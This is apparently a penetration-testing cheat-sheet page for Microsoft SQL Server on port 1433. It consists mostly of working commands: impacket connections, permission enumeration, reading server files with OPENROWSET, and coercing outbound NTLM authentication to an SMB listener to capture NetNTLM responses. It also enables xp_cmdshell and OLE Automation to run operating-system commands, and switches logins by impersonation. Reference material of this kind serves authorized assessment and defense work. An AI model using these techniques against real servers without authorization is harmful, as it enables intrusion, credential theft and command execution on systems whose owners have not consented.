---
title: "1433 - MSSQL"
description: "SQL Server permissions, data, directory and file reads, outbound NTLM and command execution."
icon: microsoft
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---

# 1433 - MSSQL

<p><i class="fa-microsoft" style="color:red;">:microsoft:</i> <strong>1433/TCP</strong></p>

<details open>

<summary>Connection and permissions</summary>

{% code title="Connect with SQL authentication; password is prompted" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=1433
DOMAIN=lab.example
USER=analyst

impacket-mssqlclient "$USER@$TARGET" -port "$PORT"
```
{% endcode %}

{% code title="Connect with Windows authentication" overflow="wrap" %}
```bash
impacket-mssqlclient "$DOMAIN/$USER@$TARGET" -windows-auth -port "$PORT"
```
{% endcode %}

{% code title="Inspect the SQL context and databases" overflow="wrap" %}
```sql
SELECT @@VERSION, SYSTEM_USER, USER_NAME();
SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
SELECT name FROM sys.databases;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```
{% endcode %}

</details>

<details open>

<summary>Database contents</summary>

{% code title="Inspect a discovered database and table" overflow="wrap" %}
```sql
USE [appdb];
SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES;
SELECT TOP (10) * FROM dbo.users;
```
{% endcode %}

</details>

<details open>

<summary>Directory and file access</summary>

{% code title="List server-side filenames" overflow="wrap" %}
```sql
EXEC master.sys.xp_dirtree N'C:\inetpub\wwwroot', 1, 1;
```
{% endcode %}

{% code title="Read a text file with bulk permissions" overflow="wrap" %}
```sql
SELECT BulkColumn FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS file_data;
```
{% endcode %}

xp_dirtree lists names. OPENROWSET reads contents only with the applicable bulk permissions and OS file access.

</details>

<details open>

<summary>Outbound NTLM authentication</summary>

{% code title="Start a dedicated SMB listener on the assessment host" overflow="wrap" %}
```bash
mkdir -p capture
sudo impacket-smbserver AUDIT ./capture -smb2support
```
{% endcode %}

{% code title="Request a UNC path on the listener" overflow="wrap" %}
```sql
EXEC master.sys.xp_dirtree N'\\192.0.2.20\AUDIT', 1, 1;
```
{% endcode %}

Replace the listener address. Permitted outbound SMB may expose a NetNTLM challenge-response; it is not an NT hash usable directly for Pass-the-Hash.

</details>

<details open>

<summary>Execution through xp_cmdshell</summary>

{% code title="Record settings, enable if permitted, then run whoami" overflow="wrap" %}
```sql
SELECT name, value_in_use FROM sys.configurations WHERE name IN ('show advanced options', 'xp_cmdshell', 'Ole Automation Procedures');
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC master.sys.xp_cmdshell 'whoami';
```
{% endcode %}

Requires configuration and execution rights. Commands normally run as the SQL service account; delegated execution may use a proxy. Restore the recorded settings afterward.

</details>

<details open>

<summary>Execution through OLE Automation</summary>

{% code title="Run a Windows command through WScript.Shell" overflow="wrap" %}
```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1;
RECONFIGURE;
DECLARE @shell int, @hr int, @exit int;
EXEC @hr = sp_OACreate 'WScript.Shell', @shell OUTPUT;
IF @hr <> 0 THROW 50000, 'COM object creation failed', 1;
EXEC @hr = sp_OAMethod @shell, 'Run', @exit OUTPUT,
    'cmd.exe /c whoami > C:\Windows\Temp\sql-audit.txt', 0, 1;
SELECT @hr AS com_status, @exit AS process_exit_code;
EXEC sp_OADestroy @shell;
```
{% endcode %}

Needs OLE procedure rights, the COM object and OS write access. Read the output using an available file-read method, remove the file and restore OLE/advanced-options settings.

</details>

<details open>

<summary>Impersonation</summary>

{% code title="Inspect allowed impersonation with Impacket" overflow="wrap" %}
```text
enum_impersonate
```
{% endcode %}

{% code title="Switch to an allowed login and return" overflow="wrap" %}
```sql
EXECUTE AS LOGIN = 'delegated_login';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;
```
{% endcode %}

</details>
